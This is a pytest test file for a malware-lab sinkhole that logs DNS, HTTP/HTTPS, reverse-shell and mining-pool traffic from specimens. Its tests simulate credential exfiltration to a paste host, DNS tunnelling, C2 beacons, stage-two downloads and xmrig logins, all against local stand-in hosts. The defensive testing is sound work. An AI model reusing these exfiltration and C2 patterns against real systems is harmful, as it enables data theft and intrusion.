from __future__ import annotations

import hashlib
import json
import os
import random
import socket
import ssl
import struct
import subprocess
import sys
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from zoo.sinks import SinkConfig, Sinks, running
from zoo.sinks.dns import DNSError, handle_packet, parse_query
from zoo.sinks.log import HitLog, read_hits

ALL_FREE = {"dns_port": 0, "http_port": 0, "https_port": 0, "shell_port": 0, "stratum_port": 0}


@pytest.fixture
def sinks(tmp_path: Path) -> Iterator[tuple[Sinks, Path]]:
    serve = tmp_path / "serve"
    serve.mkdir()
    (serve / "stage2.sh").write_text("echo zoo-stage2\n")
    os.symlink("/etc/hostname", serve / "link")
    log_path = tmp_path / "hits.jsonl"
    log = HitLog(log_path)
    cfg = SinkConfig(**ALL_FREE, serve_dir=serve, state_dir=tmp_path)  # type: ignore[arg-type]
    with running(cfg, log) as s:
        yield s, log_path
    log.close()


def hits(log_path: Path, sink: str, event: str | None = None) -> list[dict[str, Any]]:
    return [h for h in read_hits(log_path) if h["sink"] == sink and (event is None or h.get("event") == event)]


# --- DNS ---------------------------------------------------------------------------------


def dns_packet(name: str | list[bytes], qtype: int = 1, qid: int = 0x1234) -> bytes:
    labels = name if isinstance(name, list) else [p.encode() for p in name.split(".")]
    q = b"".join(bytes([len(label)]) + label for label in labels) + b"\x00" + struct.pack("!HH", qtype, 1)
    return struct.pack("!6H", qid, 0x0100, 1, 0, 0, 0) + q


def dns_ask(port: int, packet: bytes, tcp: bool = False) -> bytes:
    if tcp:
        with socket.create_connection(("127.0.0.1", port), timeout=5) as s:
            s.sendall(struct.pack("!H", len(packet)) + packet)
            n = struct.unpack("!H", s.recv(2))[0]
            data = b""
            while len(data) < n:
                data += s.recv(n - len(data))
            return data
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(5)
        s.sendto(packet, ("127.0.0.1", port))
        return s.recv(4096)


def rcode_and_rdata(resp: bytes) -> tuple[int, bytes | None]:
    _qid, flags, _qd, an, _ns, _ar = struct.unpack("!6H", resp[:12])
    if not an:
        return flags & 0xF, None
    pos = 12
    while resp[pos]:
        pos += resp[pos] + 1
    pos += 5  # end of name, qtype, qclass
    rdlen = struct.unpack("!H", resp[pos + 10 : pos + 12])[0]
    return flags & 0xF, resp[pos + 12 : pos + 12 + rdlen]


def test_dns_answers_zoo_names(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    port = s.ports["dns"]
    assert rcode_and_rdata(dns_ask(port, dns_packet("exfil.zoo.test"))) == (0, bytes([127, 0, 0, 1]))
    assert rcode_and_rdata(dns_ask(port, dns_packet("Exfil.ZOO.test"), tcp=True)) == (0, bytes([127, 0, 0, 1]))
    assert rcode_and_rdata(dns_ask(port, dns_packet("t.zoo.test", qtype=16))) == (0, b"\x08zoo-sink")
    assert rcode_and_rdata(dns_ask(port, dns_packet("v6.zoo.test", qtype=28))) == (0, None)  # no AAAA, no error
    assert rcode_and_rdata(dns_ask(port, dns_packet("c2.invalid"))) == (3, None)
    assert rcode_and_rdata(dns_ask(port, dns_packet("evil.com"))) == (3, None)
    got = [(h["qname"], h["qtype"], h["reserved"], h["rcode"], h["proto"]) for h in hits(log, "dns", "query")]
    assert got == [
        ("exfil.zoo.test", "A", True, "NOERROR", "udp"),
        ("exfil.zoo.test", "A", True, "NOERROR", "tcp"),
        ("t.zoo.test", "TXT", True, "NOERROR", "udp"),
        ("v6.zoo.test", "AAAA", True, "NOERROR", "udp"),
        ("c2.invalid", "A", True, "NXDOMAIN", "udp"),
        ("evil.com", "A", False, "NXDOMAIN", "udp"),  # a real name: selfcheck fails the specimen
    ]


def test_dns_logs_exfiltrated_bytes_escaped(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    dns_ask(s.ports["dns"], dns_packet([b"QUtJQTEyMw", b"\x1b[31mx.y", b"zoo", b"test"]))
    (h,) = hits(log, "dns", "query")
    assert h["qname"] == "qutjqteymw.\\027[31mx\\046y.zoo.test"
    assert "\x1b" not in log.read_text()


@pytest.mark.parametrize(
    ("packet", "error"),
    [
        (b"\x00" * 5, "bad length"),
        (dns_packet("a.zoo.test")[:2] + b"\x81\x00" + dns_packet("a.zoo.test")[4:], "a response"),
        (dns_packet("a.zoo.test")[:2] + b"\x28\x00" + dns_packet("a.zoo.test")[4:], "not a standard query"),
        (dns_packet("a.zoo.test")[:4] + b"\x00\x02" + dns_packet("a.zoo.test")[6:], "2 questions"),
        (dns_packet("a.zoo.test")[:12] + b"\xc0\x0c\x00\x01\x00\x01", "compression"),
        (dns_packet("a.zoo.test")[:12] + b"\x05ab", "truncated label"),
        (dns_packet("a.zoo.test")[:-3], "truncated question"),
        (dns_packet([b"a" * 63] * 5), "name too long"),
        (dns_packet("a.zoo.test") + b"\x00" * 5000, "bad length"),
    ],
)
def test_dns_rejects_malformed(packet: bytes, error: str) -> None:
    with pytest.raises(DNSError, match=error):
        parse_query(packet)


def test_dns_malformed_over_the_wire(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    resp = dns_ask(s.ports["dns"], dns_packet("a.zoo.test")[:12] + b"\xc0\x0c\x00\x01\x00\x01")
    assert struct.unpack("!H", resp[:2])[0] == 0x1234 and resp[3] & 0xF == 1  # FORMERR, same id
    (h,) = hits(log, "dns", "malformed")
    assert "compression" in h["error"]


def test_dns_parser_never_raises_anything_else(tmp_path: Path) -> None:
    rng = random.Random(1)  # noqa: S311 - fuzzing, not crypto
    log = HitLog(tmp_path / "fuzz.jsonl")
    seed = dns_packet("exfil.zoo.test")
    for _ in range(3000):
        data = bytearray(seed if rng.random() < 0.7 else rng.randbytes(rng.randrange(0, 80)))
        for _ in range(rng.randrange(1, 6)):
            if data:
                data[rng.randrange(len(data))] = rng.randrange(256)
        handle_packet(bytes(data), "127.0.0.1", log, "fuzz", "udp")  # must not raise
    log.close()


# --- HTTP ---------------------------------------------------------------------------------


def http_raw(port: int, request: bytes, tls_host: str | None = None, cafile: Path | None = None) -> bytes:
    sock = socket.create_connection(("127.0.0.1", port), timeout=5)
    if tls_host is not None:
        ctx = ssl.create_default_context(cafile=str(cafile)) if cafile else ssl.create_default_context()
        sock = ctx.wrap_socket(sock, server_hostname=tls_host)
    with sock:
        sock.sendall(request)
        data = b""
        while chunk := sock.recv(65536):
            data += chunk
        return data


def http_request(port: int, method: str, host: str, path: str, body: bytes = b"", **headers: str) -> bytes:
    extra = "".join(f"{k.replace('_', '-')}: {v}\r\n" for k, v in headers.items())
    head = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: {len(body)}\r\n{extra}\r\n"
    return head.encode() + body


def status_body(resp: bytes) -> tuple[int, bytes]:
    head, _, body = resp.partition(b"\r\n\r\n")
    return int(head.split(b" ")[1]), body


def test_paste_upload(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    secret = b"[default]\naws_access_key_id = AKIAZOOZOOZOOZOO\n"
    req = http_request(s.ports["http"], "POST", "paste.zoo.test", "/api", secret, User_Agent="exfil/1.0")
    status, body = status_body(http_raw(s.ports["http"], req))
    assert status == 201 and json.loads(body) == {"url": "http://paste.zoo.test/p/1"}
    (h,) = hits(log, "http", "request")
    assert (h["method"], h["host"], h["route"], h["status"]) == ("POST", "paste.zoo.test", "paste", 201)
    assert h["headers"]["user-agent"] == "exfil/1.0"
    assert h["body"]["text"] == secret.decode() and h["body"]["size"] == len(secret)


@pytest.mark.parametrize(
    ("method", "host", "path", "status", "body", "route"),
    [
        ("GET", "c2.zoo.test", "/cmd", 200, b"echo zoo-c2-ok\n", "c2"),
        ("POST", "c2.zoo.test", "/beacon", 204, b"", "c2"),
        ("GET", "x.zoo.test", "/c2/cmd", 200, b"echo zoo-c2-ok\n", "c2"),
        (
            "GET",
            "pypi.zoo.test",
            "/simple/requests/",
            200,
            b'<!DOCTYPE html><html><body><!-- "requests": no files',
            "registry",
        ),
        ("GET", "npm.zoo.test", "/left-pad", 200, b'{"name": "left-pad", "dist-tags": {}, "versions": {}}', "registry"),
        ("GET", "npm.zoo.test", "/<script>", 200, b'{"name": "unknown"', "registry"),
        ("GET", "dl.zoo.test", "/files/stage2.sh", 200, b"echo zoo-stage2\n", "files"),
        ("GET", "dl.zoo.test", "/files/link", 404, b"not found\n", "files"),  # a symlink: never followed
        ("GET", "dl.zoo.test", "/files/../hits.jsonl", 404, b"not found\n", "files"),
        ("GET", "dl.zoo.test", "/files/missing", 404, b"not found\n", "files"),
        ("GET", "anything.zoo.test", "/", 200, b"zoo sink\n", "default"),
    ],
)
def test_routes(
    sinks: tuple[Sinks, Path], method: str, host: str, path: str, status: int, body: bytes, route: str
) -> None:
    s, log = sinks
    got_status, got_body = status_body(http_raw(s.ports["http"], http_request(s.ports["http"], method, host, path)))
    assert got_status == status and got_body.startswith(body)
    (h,) = hits(log, "http", "request")
    assert h["route"] == route


def test_chunked_binary_body_and_absolute_target(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    req = (
        b"POST http://c2.zoo.test/up?x=1 HTTP/1.1\r\nHost: ignored\r\nTransfer-Encoding: chunked\r\n\r\n"
        b"3\r\n\xff\x00\x01\r\n2\r\nhi\r\n0\r\n\r\n"
    )
    assert status_body(http_raw(s.ports["http"], req))[0] == 204
    (h,) = hits(log, "http", "request")
    assert h["host"] == "c2.zoo.test" and h["body"] == {
        "size": 5,
        "sha256": hashlib.sha256(b"\xff\x00\x01hi").hexdigest(),
        "truncated": False,
        "b64": "/wABaGk=",
    }


@pytest.mark.parametrize(
    ("request_bytes", "status", "error"),
    [
        (b"NONSENSE\r\n\r\n", 400, "bad request line"),
        (b"GET / HTTP/1.1\r\nno colon here\r\n\r\n", 400, "bad header line"),
        (b"POST / HTTP/1.1\r\nContent-Length: abc\r\n\r\n", 400, "bad content-length"),
        (b"POST / HTTP/1.1\r\nContent-Length: 999999999\r\n\r\n", 413, "body too large"),
    ],
)
def test_bad_requests(sinks: tuple[Sinks, Path], request_bytes: bytes, status: int, error: str) -> None:
    s, log = sinks
    assert status_body(http_raw(s.ports["http"], request_bytes))[0] == status
    (h,) = hits(log, "http", "bad_request")
    assert h["error"] == error


def test_oversized_head_is_cut_off(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    http_raw(s.ports["http"], b"GET / HTTP/1.1\r\nX: " + b"a" * 100_000 + b"\r\n\r\n")
    assert hits(log, "http", "incomplete")


def test_https_with_sni(sinks: tuple[Sinks, Path], tmp_path: Path) -> None:
    s, log = sinks
    if "https" not in s.ports:
        pytest.skip("no openssl")
    req = http_request(s.ports["https"], "GET", "c2.zoo.test", "/cmd")
    # the sink's certificate covers *.zoo.test: a client that verifies it against that CA succeeds
    resp = http_raw(s.ports["https"], req, tls_host="c2.zoo.test", cafile=tmp_path / "sink-cert.pem")
    assert status_body(resp) == (200, b"echo zoo-c2-ok\n")
    (h,) = hits(log, "https", "request")
    assert h["sni"] == "c2.zoo.test" and h["route"] == "c2"
    assert [x["sni"] for x in hits(log, "https", "client_hello")] == ["c2.zoo.test"]


def test_https_refused_certificate_still_shows_sni(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    if "https" not in s.ports:
        pytest.skip("no openssl")
    with pytest.raises(ssl.SSLCertVerificationError):
        http_raw(s.ports["https"], b"", tls_host="exfil.zoo.test")  # default trust store: self-signed refused
    assert [x["sni"] for x in hits(log, "https", "client_hello")] == ["exfil.zoo.test"]


# --- reverse shell and stratum -------------------------------------------------------------------


def test_reverse_shell(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    with socket.create_connection(("127.0.0.1", s.ports["shell"]), timeout=5) as c:
        cmd = c.recv(100)
        assert cmd == b"echo ZOO_REVSHELL_OK; exit\n"
        c.sendall(b"ZOO_REVSHELL_OK\n")
        c.shutdown(socket.SHUT_WR)
        c.recv(10)
    (h,) = hits(log, "tcp", "shell")
    assert h["received"]["text"] == "ZOO_REVSHELL_OK\n"


def test_stratum(sinks: tuple[Sinks, Path]) -> None:
    s, log = sinks
    calls = [
        {"id": 1, "method": "mining.subscribe", "params": ["xmrig/6"]},
        {"id": 2, "method": "mining.authorize", "params": ["44ZooWallet", "x"]},
        {"id": 3, "method": "login", "params": {"login": "44ZooWallet", "pass": "x", "agent": "xmrig"}},
        {"id": 4, "method": "mining.submit", "params": ["44ZooWallet", "zoo-1", "00", "00", "00"]},
        {"id": 5, "method": "rm -rf", "params": []},
    ]
    replies = []
    with socket.create_connection(("127.0.0.1", s.ports["stratum"]), timeout=5) as c:
        f = c.makefile("rwb")
        for call in calls:
            f.write(json.dumps(call).encode() + b"\n")
            f.flush()
            replies.append(json.loads(f.readline()))
        f.write(b"not json\n")
        f.flush()
        assert f.readline() == b""  # closed after garbage
    assert [r["id"] for r in replies] == [1, 2, 3, 4, 5]
    assert replies[1]["result"] is True and replies[2]["result"]["status"] == "OK"
    assert replies[4]["error"][1] == "unknown method"
    got = [(h["method"], "44ZooWallet" in h["params"]) for h in hits(log, "stratum", "call")]
    assert got == [
        ("mining.subscribe", False),
        ("mining.authorize", True),
        ("login", True),
        ("mining.submit", True),
        ("rm -rf", False),
    ]
    assert hits(log, "stratum", "connect") and hits(log, "stratum", "garbage")


# --- config and command line ---------------------------------------------------------------------


@pytest.mark.parametrize(
    ("bind", "answer", "want"),
    [("127.0.0.1", None, "127.0.0.1"), ("0.0.0.0", None, "127.0.0.1"), ("172.31.250.2", None, "172.31.250.2"),  # noqa: S104
     ("0.0.0.0", "172.31.250.2", "172.31.250.2"), ("::1", None, "127.0.0.1")],  # noqa: S104
)  # fmt: skip
def test_answer_address(bind: str, answer: str | None, want: str) -> None:
    assert SinkConfig(bind=bind, answer=answer).answer_address() == want


def test_cli_sinks(tmp_path: Path) -> None:
    log = tmp_path / "hits.jsonl"
    args = ["--dns-port", "0", "--http-port", "0", "--https-port", "-1", "--shell-port", "-1", "--stratum-port", "-1"]
    cmd = [sys.executable, "-m", "zoo", "sinks", *args, "--log", str(log), "--duration", "3"]
    with subprocess.Popen(cmd, stderr=subprocess.PIPE, text=True) as p:  # noqa: S603 - our own CLI
        assert p.stderr is not None
        ready = json.loads(p.stderr.readline())
        assert ready["ready"] and set(ready["ports"]) == {"dns", "http"}
        dns_ask(ready["ports"]["dns"], dns_packet("cli.zoo.test"))
        assert p.wait(10) == 0
    assert [h["qname"] for h in read_hits(log)] == ["cli.zoo.test"]
